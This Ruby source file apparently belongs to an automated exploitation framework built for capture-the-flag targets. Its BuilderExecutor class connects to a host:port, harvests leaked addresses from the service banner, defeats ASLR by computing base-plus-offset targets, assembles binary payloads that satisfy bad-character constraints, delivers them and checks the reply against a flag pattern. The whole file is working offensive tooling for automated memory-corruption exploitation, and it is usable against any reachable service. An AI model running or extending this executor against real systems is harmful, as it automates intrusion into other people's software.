# frozen_string_literal: true

require "tmpdir"
require "augure"
require_relative "stage"
require_relative "address_space"
require_relative "constraint_check"
require_relative "observation"
require_relative "payload_builder"

module Lictor
  # The builder-delivered executor: it DELIVERS the payload it built,
  # over the Tube seam, and reads the flag. This is the loop closed
  # WITHOUT ronin - no hand-written per-target exploit, no external
  # arsenal. augure decides the technique, the builder assembles the
  # bytes from facts, this executor sends them and reads the result.
  #
  # The result is STRUCTURED: success/fail plus a TYPED reason
  # (Observation::REASONS) so a miss feeds the learning loop as an
  # observation, not a black box:
  #   - constraint_violated : the bytes break a build_constraint augure
  #                           decided (nul_free/badchars/...) - refused
  #                           BEFORE the wire
  #   - base_unresolved     : no measured offset / no ASLR base to anchor
  #   - missing_primitive   : the facts do not supply a gadget/symbol/
  #                           address the technique needs
  #   - no_flag             : delivered, but the flag regex never matched
  #
  # Single-connection multi-stage: the leak and the strike ride ONE
  # Stage (one socket, one ASLR). A value the service volunteers (or a
  # leak round answers) is anchored against the binary's own static
  # offsets (sym_addr facts) and the strike's leak:NAME targets are
  # computed base+offset - never a per-target constant.
  class BuilderExecutor
    DEFAULT_READ = 4096

    def initialize(reference_oracle: false)
      # reference_oracle is irrelevant here (no named-exploit oracle);
      # the kwarg keeps Executor.resolve uniform.
    end

    # The executor interface (uniform with Manual/Ronin), plus the build
    # inputs the Run loop forwards: facts, binary, packs,
    # build_constraints (augure's decision). payload: a pre-built file
    # delivered as-is (skips the build).
    def execute(target:, technique:, recipe: nil, exploit_name: nil, payload: nil,
      timeout: 5, flag_regex: nil, params: nil, facts: nil, binary: nil,
      packs: nil, build_constraints: nil, out: nil)
      host, port = target.split(":", 2)
      return missing("no host:port target") unless host && port

      facts_obj = facts.is_a?(Augure::Facts) ? facts : Augure::Facts.parse(facts.to_s)
      out ||= File.join(Dir.mktmpdir("lictor_build"), "payload.bin")

      stage = Stage.tcp(host, port, timeout: timeout)
      begin
        deliver(stage: stage, technique: technique, facts: facts_obj, binary: binary,
          packs: packs, build_constraints: build_constraints, flag_regex: flag_regex,
          payload: payload, out: out)
      rescue TubeError => e
        fail_with(technique, :missing_primitive, "the transport failed: #{e.message}")
      ensure
        stage.close
      end
    end

    private

    def deliver(stage:, technique:, facts:, binary:, packs:, build_constraints:, flag_regex:, payload:, out:)
      # the greeting may already carry a volunteered leak (a service
      # that prints its own addresses on connect)
      greeting = stage.recv
      stage.leaks.merge!(Harvest.parse_banner(greeting))

      # a pre-built payload is delivered as-is: no build, no stage
      # arithmetic (the operator already assembled it)
      if payload
        bytes = File.binread(payload)
        return deliver_bytes(stage, bytes, technique, flag_regex, nil)
      end

      # does the strike reference leaks the facts do not yet carry?
      needed = unresolved_leaks(technique, facts, packs)
      if needed.any?
        enriched = run_leak_stage(stage, technique, facts, binary, packs, needed, out)
        return enriched if enriched.is_a?(Hash) # a typed failure short-circuits
        facts = enriched
      end

      build = safe_build(binary: binary, facts: facts, technique: technique, out: out, packs: packs)
      return build if build.is_a?(Hash) && build[:reason] # typed build failure

      bytes = File.binread(build[:path])
      # APPLY the constraints augure decided, on the CONCRETE payload
      # (CONTRACT-constraints.md §6): the SMT proof is augure's; lictor
      # re-runs the same checks over its assembled bytes and keeps the
      # honesty labels (arithmetic-only, never proven - no solver here).
      constraints = ConstraintCheck.from_decision(
        {build_constraints: build_constraints, constraints: (build_constraints.is_a?(Array) ? build_constraints : nil)},
        technique: technique
      )
      verdict = ConstraintCheck.check(constraints: constraints,
        context: {word: build[:ret], value: build[:ret], addr: build[:ret],
                  words: [build[:ret]].compact, length: bytes.bytesize})
      unless verdict[:ok]
        detail = verdict[:blocking].map { |r| "#{r[:kind]} #{r[:status]} (#{r[:detail]})" }.join("; ")
        return fail_with(technique, :constraint_violated, detail, build: build)
      end

      deliver_bytes(stage, bytes, technique, flag_regex, build)
    end

    def deliver_bytes(stage, bytes, technique, flag_regex, build)
      stage.strike!(payload: bytes)
      transcript = stage.transcript
      flag = flag_regex && transcript[/#{flag_regex}/]
      if flag
        result(technique, executed: true, success: true, reason: :success,
          flag: flag, output: transcript, build: build)
      elsif flag_regex
        result(technique, executed: true, success: false, reason: :no_flag,
          output: transcript, build: build,
          detail: "delivered #{bytes.bytesize} bytes; the flag pattern never matched the #{transcript.bytesize}-byte reply")
      else
        # no oracle: delivery happened, success is unknown (the honest
        # weaker answer - never claim a flag we cannot see)
        result(technique, executed: true, success: nil, reason: :no_flag,
          output: transcript, build: build,
          detail: "delivered #{bytes.bytesize} bytes; no flag regex to judge the reply")
      end
    end

    # The leak stage, on the SAME connection: anchor the module base from
    # a leaked symbol whose static offset the facts carry (sym_addr),
    # then compute each needed strike target base+offset and enrich the
    # facts with those observed-live absolute addresses.
    def run_leak_stage(stage, technique, facts, binary, packs, needed, out)
      # a buildable-now leak layout (no leak: refs) is the leak trigger
      # to send; otherwise rely on the volunteered greeting leak
      leak_variant = buildable_leak_layout(technique, facts, packs)
      if leak_variant
        lb = safe_build(binary: binary, facts: facts, technique: technique, out: out,
          packs: packs, only_variant: leak_variant)
        return lb if lb.is_a?(Hash) && lb[:reason]

        begin
          stage.leak!(payload: File.binread(lb[:path]))
        rescue StageError => e
          return fail_with(technique, :base_unresolved, e.message)
        end
      end

      space = anchor(stage.leaks, facts)
      unless space
        return fail_with(technique, :base_unresolved,
          "no leak to anchor a base: the service volunteered #{stage.leaks.keys.inspect}, " \
          "no sym_addr fact names any of them")
      end

      extra = +facts.to_s
      needed.each do |name|
        off = sym_off(facts, name)
        unless off
          return fail_with(technique, :missing_primitive,
            "the strike needs leak:#{name} but no sym_addr(\"#{name}\") fact gives its static offset to compute base+offset")
        end

        extra << %(leaked_address("#{name}", #{space.at(off)}).\n)
      end
      Augure::Facts.parse(extra)
    end

    # base = leaked(anchor) - sym_off(anchor), for the first leaked
    # symbol the facts also give a static offset for.
    def anchor(leaks, facts)
      leaks.each do |name, runtime|
        off = sym_off(facts, name)
        next unless off

        return AddressSpace.anchor(name: name, runtime: runtime, static_off: off)
      end
      nil
    end

    def sym_off(facts, name)
      entry = Array(facts.rel("sym_addr")).find { |n, _| n == name }
      entry&.last
    end

    # leak:NAME refs of the technique's strike layouts not satisfied by
    # the facts in hand.
    def unresolved_leaks(technique, facts, packs)
      have = Array(facts.rel("leaked_address")).map(&:first)
      layout_leaks(technique, facts, packs).reject { |n| have.include?(n) }.uniq
    end

    def layout_leaks(technique, _facts, packs)
      PayloadBuilder.layouts_for(technique, Array(packs)).flat_map do |(_, layout)|
        layout.flat_map do |slot|
          slot[1..].select { |r| r.is_a?(String) && r.start_with?("leak:") }.map { |r| r.split(":", 2).last }
        end
      end
    rescue PayloadBuilder::BuildError
      []
    end

    # a layout whose refs the facts satisfy WITHOUT any leak (the leak
    # trigger to send on the connection). Returns its name or nil.
    def buildable_leak_layout(technique, facts, packs)
      have = Array(facts.rel("leaked_address")).map(&:first)
      PayloadBuilder.layouts_for(technique, Array(packs)).find do |(_, layout)|
        leaks = layout.flat_map { |slot| slot[1..].select { |r| r.is_a?(String) && r.start_with?("leak:") }.map { |r| r.split(":", 2).last } }
        leaks.any? && leaks.all? { |n| have.include?(n) }
      end&.first
    rescue PayloadBuilder::BuildError
      nil
    end

    def safe_build(binary:, facts:, technique:, out:, packs:, only_variant: nil)
      PayloadBuilder.build(binary: binary, facts: facts.to_s, technique: technique,
        out: out, packs: packs)
    rescue PayloadBuilder::BuildError => e
      reason = Observation.classify_build_error(e.message)
      fail_with(technique, reason, e.message)
    end

    def missing(detail)
      {executed: false, success: false, reason: :missing_primitive, detail: detail,
       observation: Observation.record(technique: nil, reason: :missing_primitive, detail: detail)}
    end

    def fail_with(technique, reason, detail, build: nil)
      result(technique, executed: false, success: false, reason: reason, detail: detail, build: build)
    end

    def result(technique, executed:, success:, reason:, detail: nil, flag: nil, output: nil, build: nil)
      {
        executed: executed, success: success, reason: reason, flag: flag,
        output: output, detail: detail,
        handoff: nil, exploit: nil,
        build: build && {offset: build[:offset], ret: build[:ret_source], variant: build[:variant], size: build[:size]},
        observation: Observation.record(technique: technique, reason: reason, detail: detail)
      }
    end
  end
end
